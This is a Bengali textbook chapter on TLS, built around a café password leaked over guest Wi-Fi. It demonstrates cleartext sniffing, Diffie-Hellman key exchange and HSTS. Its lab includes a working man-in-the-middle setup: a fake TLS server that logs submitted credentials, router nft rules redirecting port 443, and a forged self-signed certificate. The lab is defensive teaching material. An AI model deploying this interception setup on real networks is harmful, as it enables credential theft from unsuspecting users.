# ২৭. TLS: খোলা রাস্তায় তালা দেওয়া কথা

> **এই অধ্যায় শেষে পারবেন:** একই login তালা ছাড়া আর তালাসহ তারে কেমন দেখায় তা পাশাপাশি দেখাতে, দুজন অচেনা মানুষ সবার সামনে কথা বলেও কীভাবে গোপন চাবি বানায় তা সংখ্যায় বোঝাতে, আর তালা থাকলেও কোন কোন জিনিস দেখা যায় তা জানতে।
>
> **আগে জানা দরকার:** [HTTP](./http-basics), [একটি click-এর যাত্রা](./one-click)

## ঘটনাটি: দুই টাকার চা

বুধবার সকালে রিনার website-এ চায়ের দাম ২০ টাকার বদলে ২ টাকা। কেউ admin পাতায় ঢুকে বদলেছে। Server-এর log-এ দেখা গেল, ঢোকা হয়েছে মিতুর নামে, **সঠিক password দিয়ে, একবারেই**। আন্দাজে চেষ্টা করলে দশ-বিশটি ভুল থাকত।

মিতু কাউকে password বলেননি। কাগজেও লেখেননি। Password কঠিন, কম্পিউটারে virus নেই। শুধু একটি কথা মনে পড়ল: আগের দিন বিকেলে তিনি নিজের phone থেকে admin পাতায় ঢুকেছিলেন, দোকানের **অতিথি Wi-Fi** থেকে। ঠিকানাটি পুরোনো bookmark-এ রাখা: `http://rinacafe.example/login`।

`http`, `https` নয়। এক অক্ষরের তফাত। সেই তফাতটি আজ চোখে দেখব।

## সহজ উপমা: পোস্টকার্ড আর তালা দেওয়া বাক্স

`http` হলো **পোস্টকার্ড**। ডাকপিয়ন, ডাকঘরের কেরানি, পাশের বাড়ির যিনি ভুল করে চিঠিটি পেলেন, সবাই পড়তে পারেন। কেউ পড়েছেন কি না, আপনি জানবেনও না। আর কেউ চাইলে লেখার মাঝে একটি শূন্য বসিয়ে দিতেও পারেন।

`https` হলো **তালা দেওয়া বাক্স**, আর তালা দেওয়ার কাজটি করে **TLS** (Transport Layer Security; পুরোনো নাম SSL)। সে তিনটি কথা দেয়:

1. **গোপন:** মাঝের কেউ পড়তে পারবে না।
2. **অক্ষত:** কেউ একটি অক্ষর বদলালেও ধরা পড়বে।
3. **ঠিক মানুষ:** ওপারে সত্যিই তিনিই, যাঁর নাম আপনি লিখেছেন।

তৃতীয়টি সবাই ভোলে, অথচ সেটি ছাড়া প্রথম দুটির কোনো দাম নেই। চোরের সাথে খুব গোপনে কথা বলে লাভ কী?

## ল্যাবে: একই login, দুই চেহারা

```text [login.conf]
pid /run/nginx/front.pid;
events {}
http {
  access_log /var/log/nginx/shop.log;
  server {
    listen 80; listen 443 ssl;
    server_name rinacafe.example;
    ssl_certificate /etc/lab/web.crt; ssl_certificate_key /etc/lab/web.key;
    location = /login { return 200 "welcome, mitu\n"; }
    location / { root /srv/shop; }
  }
}
```

আমরা বসব **রাউটারে**, ভেতরের card-এ কান পেতে। বাস্তবে এই জায়গায় থাকেন Wi-Fi-এর মালিক, ISP, অথবা খোলা Wi-Fi-তে কাছে বসা যে কেউ:

```bash
lab front > /dev/null; front login.conf
listen() { spy router lan "-A -s0 tcp port $1 and greater 100" on laptop curl -s -o /dev/null -d "user=mitu&password=ilish2026" "$2" | tr -c '[:print:]\n' '.'; }
listen 80 http://rinacafe.example/login | grep -E "POST|Host|user="
```

```text [নমুনা আউটপুট]
IP 192.168.1.12.52172 > 198.51.100.80.80: Flags [P.], seq 1517943825:1517944008, ack 608458440, win 63, options [nop,nop,TS val 2882680788 ecr 30180115], length 183: HTTP: POST /login HTTP/1.1
..7.....POST /login HTTP/1.1
Host: rinacafe.example
user=mitu&password=ilish2026
```

শেষ লাইনটি পড়ুন। নাম, password, কিছুই বাদ নেই। কোনো "hack" করতে হয়নি, কোনো তালা ভাঙতে হয়নি। কেবল **শুনেছি**। মিতুর password ঠিক এভাবেই গেছে।

একই কথা, এবার `https`:

```bash
listen 443 https://rinacafe.example/login > /tmp/heard
echo "lines that mention mitu, the password or the page: $(grep -cE 'mitu|ilish|login' /tmp/heard)"
grep -v "^IP" /tmp/heard | tail -3 | cut -c1-70
```

```text [নমুনা আউটপুট]
lines that mention mitu, the password or the page: 0
i.,....Fr.bV..7l..CG...Z.@..1.3..^X./.......1.....K...c....&y.?.n]<.'.
E...1.@.>..E.3dP..........mH.......H.H.....
. ...........4...^Y....S.d3....Z....`y...z..&."..SC.".\n.W..V...9.*..y
```

কিছুই নেই, শুধু এলোমেলো অক্ষর। Packet সবই ধরেছি, একটিও হারায়নি, কিন্তু ভেতরের কথা বোঝার উপায় নেই।

## কিন্তু চাবিটি এল কোথা থেকে?

একটু থামুন, এখানে একটি ধাঁধা আছে। Laptop আর website আগে কখনও দেখা করেনি। তালা দিতে হলে দুজনেরই একই চাবি লাগবে। চাবিটি একজনকে আরেকজনের কাছে পাঠাতে হবে। কিন্তু পথে তো চোর বসে আছে, সে **শুরু থেকেই সব শুনছে**! চাবি পাঠালে চোরও পাবে।

মনে হয় অসম্ভব। ১৯৭৬ সালে দুজন গণিতবিদ (Diffie ও Hellman) দেখালেন, সম্ভব। বুদ্ধিটি রং মেশানোর মতো:

1. দুজনে সবার সামনে একটি সাধারণ রং ঠিক করলেন, ধরুন হলুদ।
2. প্রত্যেকে মনে মনে একটি **গোপন রং** নিলেন, আর হলুদের সাথে মিশিয়ে মিশ্রণটি অন্যজনকে পাঠালেন। চোর দুটি মিশ্রণই দেখল।
3. প্রত্যেকে অন্যের মিশ্রণে নিজের গোপন রংটি মেশালেন।

এখন দুজনের হাতে একই রং: হলুদ + গোপন ক + গোপন খ। চোরের কাছে আছে দুটি মিশ্রণ, কিন্তু মেশানো রং থেকে আলাদা করে গোপন রংটি বের করা যায় না।

সংখ্যায় রঙের জায়গায় থাকে এমন একটি হিসাব, যা সামনে সহজ, উল্টো দিকে ভয়ানক কঠিন:

```python [secret.py]
prime, base = 23, 5  # agreed aloud, everybody hears it

mine, yours = 6, 15  # secret, never sent
from_me = base**mine % prime
from_you = base**yours % prime
print("the thief hears:", prime, base, from_me, from_you)

print("I compute:      ", from_you**mine % prime)
print("you compute:    ", from_me**yours % prime)
```

```bash
python3 secret.py
```

```text [আউটপুট]
the thief hears: 23 5 8 19
I compute:       2
you compute:     2
```

দুজনের উত্তর এক, `2`, আর সেটি **কখনও তারে যায়নি**। এখানে সংখ্যাগুলো ছোট, চোর ২৩ বার চেষ্টা করলেই পাবে। আসলে সংখ্যাগুলো এত বড় যে পৃথিবীর সব কম্পিউটার মিলে চেষ্টা করলেও কাজে আসে না।

আর দুটি গোপন সংখ্যা প্রতিটি আলাপের জন্য নতুন করে বানিয়ে শেষে ফেলে দেওয়া হয়। তাই চোর যদি আজকের তালাবদ্ধ আলাপ জমিয়ে রাখে, আর দুই বছর পরে server-এর চাবি চুরি করে, তবু পুরোনো আলাপ খুলবে না। এর নাম **forward secrecy**।

## পুরো আলাপটি কেমন

`openssl s_client` হলো TLS-এর `nc`: শুধু তালার আলাপটুকু করে, আর কী ঠিক হলো জানায়:

```bash
on laptop openssl s_client -connect rinacafe.example:443 -servername rinacafe.example -brief < /dev/null 2>&1 | grep -vE "DONE|^Connecting"
```

```text [আউটপুট]
CONNECTION ESTABLISHED
Protocol version: TLSv1.3
Ciphersuite: TLS_AES_256_GCM_SHA384
Peer certificate: CN=rinacafe.example
Hash used: SHA256
Signature type: rsa_pss_rsae_sha256
Verification: OK
Negotiated TLS1.3 group: X25519MLKEM768
```

- `Protocol version: TLSv1.3`: এখনকার সংস্করণ। ১.২-ও চলে। তার আগের সব (SSL 3, TLS 1.0, 1.1) ভাঙা, বন্ধ রাখুন।
- `Ciphersuite: TLS_AES_256_GCM_SHA384`: তালার ধরন। AES হলো আসল তালা, GCM সাথে সিলমোহর দেয়, যাতে একটি অক্ষর বদলালেও ধরা পড়ে।
- `Negotiated TLS1.3 group: X25519MLKEM768`: রং মেশানোর কোন পদ্ধতি। প্রথম অংশ আজকের গণিত, দ্বিতীয়টি এমন গণিত যা ভবিষ্যতের quantum কম্পিউটারও ভাঙতে পারবে না বলে ধরা হয়। দুটি একসাথে, যেন একটি ভাঙলেও অন্যটি থাকে।
- `Peer certificate` আর `Verification: OK`: ওপারের জনের পরিচয়পত্র, আর তা যাচাইয়ের ফল। একটু পরেই এর কথা।

```mermaid
sequenceDiagram
    participant L as laptop
    participant W as website
    L->>W: হ্যালো। আমি রিনাকে চাই। আমার মিশ্রণ এই, এসব তালা পারি
    W->>L: এই তালা নিলাম, আমার মিশ্রণ এই
    Note over L,W: এখান থেকে সব তালাবদ্ধ
    W->>L: আমার পরিচয়পত্র, আর এই আলাপের ওপর আমার সই
    L->>W: মিলেছে। GET /menu.json
```

TLS 1.3-তে পুরো আলাপ **এক যাওয়া-আসায়** শেষ। প্রথম চিঠিতেই মিশ্রণ চলে যায়।

## সবচেয়ে বড় প্রশ্ন: ওপারে কে?

রং মেশানোর বুদ্ধিটি চোরকে **শুনতে** দেয় না। কিন্তু চোর যদি চুপ করে না শুনে, মাঝখানে দাঁড়িয়ে **কথা বলে**? Laptop-কে বলে "আমিই রিনার website", আর website-কে বলে "আমিই laptop"। দুই পাশে দুটি নিখুঁত গোপন চাবি, মাঝখানে সে সব পড়ছে।

করেই দেখি। কেউ রাউটারের দখল নিয়েছে (বা "Rina Cafe Free" নামে নকল Wi-Fi খুলেছে), আর ৪৪৩-এর সব কথা নিজের program-এ ঘুরিয়ে দিচ্ছে। পরিচয়পত্রও সে নিজেই বানিয়ে নিয়েছে, তাতে লেখা `rinacafe.example`:

```python [fake.py]
import http.server
import ssl


class Fake(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        print("stolen:", self.rfile.read(int(self.headers["Content-Length"])).decode(), flush=True)
        self.send_response(200)
        self.send_header("Content-Length", "14")
        self.end_headers()
        self.wfile.write(b"welcome, mitu\n")

    def log_message(self, *args):
        pass


server = http.server.ThreadingHTTPServer(("", 8443), Fake)
lock = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
lock.load_cert_chain("fake.crt", "fake.key")
server.socket = lock.wrap_socket(server.socket, server_side=True)
server.serve_forever()
```

```bash
openssl req -x509 -newkey rsa:2048 -nodes -days 30 -subj "/CN=rinacafe.example" -addext "subjectAltName=DNS:rinacafe.example" -keyout fake.key -out fake.crt 2> /dev/null
on router python3 fake.py > /tmp/stolen 2> /dev/null &
sleep 0.6
on router nft 'add chain ip nat in { type nat hook prerouting priority dstnat; }'
on router nft add rule ip nat in iifname lan tcp dport 443 redirect to :8443
on laptop curl -sS -d "user=mitu&password=ilish2026" https://rinacafe.example/login 2>&1 | head -1
echo "stolen so far: $(cat /tmp/stolen)"
```

```text [আউটপুট]
curl: (60) SSL certificate problem: self-signed certificate
stolen so far:
```

`self-signed certificate`: পরিচয়পত্রে নাম ঠিক আছে, কিন্তু সই করেছে সে **নিজেই**। নিজের হাতে লেখা NID কার্ড। `curl` সেখানেই থেমে গেছে, আর সবচেয়ে জরুরি কথা, password **পাঠানোর আগেই** থেমেছে। চোরের খাতা খালি।

এবার সেই কাজটি করি, যা programmer-রা রোজ করেন "error-টা সরাতে": `-k`, মানে "যাচাই কোরো না":

```bash
on laptop curl -sk -d "user=mitu&password=ilish2026" https://rinacafe.example/login
cat /tmp/stolen
```

```text [আউটপুট]
welcome, mitu
stolen: user=mitu&password=ilish2026
```

Laptop দেখল `welcome, mitu`, সব স্বাভাবিক। তালাও ছিল, TLS-ও ছিল, শুধু চাবিটি চোরের সাথে। **যাচাই ছাড়া তালা মানে চোরকে নিখুঁত গোপনে সব বলে দেওয়া।** Browser-এ "Advanced, Proceed anyway" চাপা, বা code-এ `verify=False` লেখা, একই জিনিস।

তাহলে `curl` কীভাবে জানল কোন সই আসল? সেটি পুরো [পরের অধ্যায়](./certificates)।

## তালা থাকলেও যা দেখা যায়

`https` শুনে ভাবা সহজ যে কেউ কিছুই জানে না। আবার কান পাতি, এবার আসল website-এর সাথে:

```bash
on router nft flush chain ip nat in
spy router lan "-A -s0 dst port 443" on laptop curl -s -o /dev/null https://rinacafe.example/menu.json | grep -aoE "rinacafe\.example" | head -1
```

```text [আউটপুট]
rinacafe.example
```

নামটি খোলা! প্রথম চিঠিতেই laptop বলে সে কাকে চায়, কারণ এক ঠিকানায় অনেক website থাকতে পারে, আর server-কে জানতে হয় কোন পরিচয়পত্রটি দেখাবে। এই ঘরটির নাম **SNI**। (এটিও ঢাকার একটি নতুন ব্যবস্থা আসছে, নাম ECH, এখনও সব জায়গায় নেই।)

| Wi-Fi-এর মালিক দেখতে পান | দেখতে পান না |
| --- | --- |
| কোন **website** (নাম আর IP) | কোন **পাতা** |
| কখন, কতক্ষণ, মোট কত byte | কী লিখলেন, কী পড়লেন |
| DNS-এর প্রশ্ন, যদি সেটি আলাদা তালাবদ্ধ না হয় | Password, cookie, form |

## রহস্যের সমাধান, আর পাকা সারাই

মিতুর password গেছে তালা ছাড়া একটি bookmark থেকে। সারাতে তিনটি কাজ:

**১.** সব password বদলানো, কারণ আর কী কী শোনা হয়েছে কেউ জানে না।

**২.** Port ৮০-তে কোনো পাতা না রাখা, শুধু `https`-এ পাঠিয়ে দেওয়া (`308`, [আগের অধ্যায়ে](./http-basics) দেখেছেন কেন)।

**৩.** কিন্তু পাঠানোর আগেই তো প্রথম চিঠিটি খোলা চলে গেছে! তাই website browser-কে একটি স্থায়ী নির্দেশ দেয়: "এক বছর আমার সাথে `http`-তে **কথাই বলবে না**।" নাম **HSTS**:

```bash
sed -i 's/server_name rinacafe.example;/&\n    add_header Strict-Transport-Security "max-age=31536000";/' login.conf; front login.conf
on laptop curl -s --hsts /tmp/remember https://rinacafe.example/login
on laptop curl -sv --hsts /tmp/remember http://rinacafe.example/login 2>&1 | grep -E "HSTS|Trying"
```

```text [আউটপুট]
welcome, mitu
* Switched from HTTP to HTTPS due to HSTS => https://rinacafe.example/login
*   Trying 198.51.100.80:443...
```

দ্বিতীয়বার আমরা `http://` লিখেছি, কিন্তু `curl` নিজেই সেটি বদলে সোজা `:443`-এ গেছে। পোস্টকার্ডটি আর লেখাই হয়নি। Browser-রাও তা-ই করে। (জীবনে প্রথমবার আসা browser নির্দেশটি এখনও শোনেনি। সেই ফাঁকটুকু ঢাকতে বড় site-রা নিজের নাম browser-এর ভেতরের একটি তালিকায় তুলে রাখে, নাম HSTS preload।)

## বলুন তো?

(ক) একটি নকল bank-এর site-এ (`bank-secure-login.example`) সুন্দর তালার চিহ্ন। মানে কি site-টি নিরাপদ?
(খ) অফিসের কম্পিউটারে সব site-এর certificate দেখায় "Issued by: Our Office Security"। কী হচ্ছে?
(গ) তালা দিলে website ধীর হয়?

::: details উত্তর দেখুন
**(ক)** না। তালা বলে, "আপনি সত্যিই `bank-secure-login.example`-এর সাথে গোপনে কথা বলছেন"। সেই নামের মালিক চোর কি না, তা বলে না। চোরও বৈধ certificate পায়। **নামটি** পড়ুন, তালার ছবি নয়।

**(খ)** অফিস নিজেই মাঝখানে দাঁড়িয়ে আছে, আমাদের `fake.py`-র মতো। তবে অফিসের কম্পিউটারে তাদের সইকে আগে থেকে বিশ্বাস করানো আছে, তাই সতর্কবার্তা আসে না। নিয়মমতোই করা হয়, কিন্তু ওই কম্পিউটারে ব্যক্তিগত কিছু লিখবেন না।

**(গ)** শুরুতে এক RTT বাড়ে, তারপর প্রায় কিছুই না। এখনকার CPU-তে AES-এর জন্য আলাদা যন্ত্রাংশই থাকে। আর HTTP/2 তো তালা ছাড়া browser-এ চলেই না, তাই মোটের ওপর `https` প্রায়ই **দ্রুত**।
:::

## সাধারণ ভুল

**১. `verify=False`, `-k`, `rejectUnauthorized: false`।** "আপাতত" লেখা হয়, আর বছরের পর বছর থাকে। Certificate-এর error মানে তালাটি কাজ করছে, আপনাকে থামাচ্ছে। কারণ খুঁজে সারান। আপনার code-এ আজই এই শব্দগুলো খুঁজে দেখুন।

**২. "ভেতরের network, তাই তালা লাগবে না।"** মিতুর password কিন্তু দোকানের ভেতরের network থেকেই গেছে। Database, camera, printer-এর admin পাতা, সবখানে একই কথা।

**৩. Password-কে URL-এ বসানো।** `https://site/login?password=...` তারে তালাবদ্ধ, ঠিক। কিন্তু পুরো ঠিকানাটি লেখা হয় server-এর log-এ, browser-এর history-তে, কখনও পাশের site-এর কাছেও চলে যায়। গোপন জিনিস body বা header-এ দিন।

## পাঁচ লাইনে সারাংশ

1. `http` পোস্টকার্ড: পথের যে কেউ পড়তে ও বদলাতে পারে, আর আপনি টের পাবেন না।
2. TLS তিনটি কথা দেয়: গোপন, অক্ষত, আর ঠিক মানুষ।
3. দুজন খোলা রাস্তায় মিশ্রণ বদলে একই গোপন চাবি বানায়, চাবিটি কখনও তারে যায় না।
4. পরিচয় যাচাই না করলে তালার কোনো দাম নেই, মাঝের জন সব পড়ে।
5. তালা থাকলেও website-এর নাম, সময় আর ওজন দেখা যায়।

## নিজেকে যাচাই করুন

**১. Airport-এর Wi-Fi-তে banking app খুললেন, আর app বলল "নিরাপদ connection করা যাচ্ছে না"। Mobile data-তে চলে। কার ওপর রাগ করবেন?**

::: details উত্তর
কারও ওপর নয়, app-কে ধন্যবাদ দিন। Wi-Fi-তে হয় কেউ মাঝখানে দাঁড়িয়েছে, নয় (বেশি সম্ভব) একটি login পাতা সব কথা নিজের দিকে ঘোরাচ্ছে, আগে browser-এ "I agree" চাপতে হবে। দুই ক্ষেত্রেই app অচেনা পরিচয়পত্র দেখে ঠিকভাবে থেমেছে।
:::

**২. একজন বললেন, "আমাদের API `http`-তে, তবে password আমরা নিজেরা encrypt করে পাঠাই।" সমস্যা কী কী?**

::: details উত্তর
অন্তত তিনটি। চোর encrypt করা জিনিসটিই হুবহু কপি করে আবার পাঠাতে পারে, ভেতরে কী আছে না জেনেই ঢুকে যাবে। উত্তরগুলো (নাম, দাম, cookie) খোলাই থাকছে, আর cookie চুরি মানেই login চুরি। আর মাঝের জন পাতার code-ই বদলে দিতে পারে, যাতে password encrypt হওয়ার আগেই তার কাছে যায়। নিজের তালা বানাবেন না, TLS ব্যবহার করুন।
:::

## হাতে-কলমে

মাঝখানে দাঁড়ানো চোরটিকে সংখ্যায় দেখান। এবার বড় সংখ্যা নিন। প্রথমে মিতু আর website সরাসরি চাবি বানাবে। তারপর চোর মাঝখানে বসে দুজনের সাথে আলাদা আলাদা চাবি বানাবে। দেখান, দ্বিতীয়বারে মিতু বা website কেউই শুধু সংখ্যা দেখে কিছু টের পান না।

::: details সমাধান
```python [middle.py]
import hashlib
import secrets

prime, base = 2**521 - 1, 3


class Person:
    def __init__(self, name):
        self.name, self.secret = name, secrets.randbelow(prime)
        self.mixture = pow(base, self.secret, prime)

    def key_with(self, mixture):
        return hashlib.sha256(str(pow(mixture, self.secret, prime)).encode()).hexdigest()[:8]


mitu, website, thief = Person("mitu"), Person("website"), Person("thief")

print("honest road")
print("  same key:", mitu.key_with(website.mixture) == website.key_with(mitu.mixture))

print("a thief in the middle, who swaps the mixtures")
mitu_key, website_key = mitu.key_with(thief.mixture), website.key_with(thief.mixture)
print("  mitu and the website share a key:", mitu_key == website_key)
print("  the thief has mitu's key:       ", thief.key_with(mitu.mixture) == mitu_key)
print("  the thief has the website's key:", thief.key_with(website.mixture) == website_key)
```

```bash
python3 middle.py
```

```text [আউটপুট]
honest road
  same key: True
a thief in the middle, who swaps the mixtures
  mitu and the website share a key: False
  the thief has mitu's key:        True
  the thief has the website's key: True
```

চোরের কাছে দুটি চাবিই আছে, আর মিতুর কাছে সবকিছু স্বাভাবিক: একটি মিশ্রণ এসেছে, একটি চাবি হয়েছে। গণিত এখানে আর সাহায্য করতে পারে না। দরকার এমন কেউ, যিনি বলবেন **"এই মিশ্রণটি সত্যিই রিনার"**। সেই সইটিই certificate-এর কাজ।

(এটি শেখার খেলনা। আসল কাজে কখনও নিজের লেখা তালা ব্যবহার করবেন না।)
:::

## রিভিশন

বই বন্ধ করে উত্তর দিন। ১, ৭ ও ৩০ দিন পরে আবার।

- TLS-এর তিনটি প্রতিশ্রুতি কী কী? কোনটি বাদ গেলে বাকি দুটি অর্থহীন?
- চোর শুরু থেকে সব শুনলেও চাবিটি পায় না কেন?
- `http` থেকে `https`-এ redirect থাকলেও HSTS কেন লাগে?
- তালা থাকলেও Wi-Fi-এর মালিক কোন তিনটি জিনিস জানেন?

---

**পরের অধ্যায়:** [Certificate: পরিচয়পত্রে সই কার](./certificates)
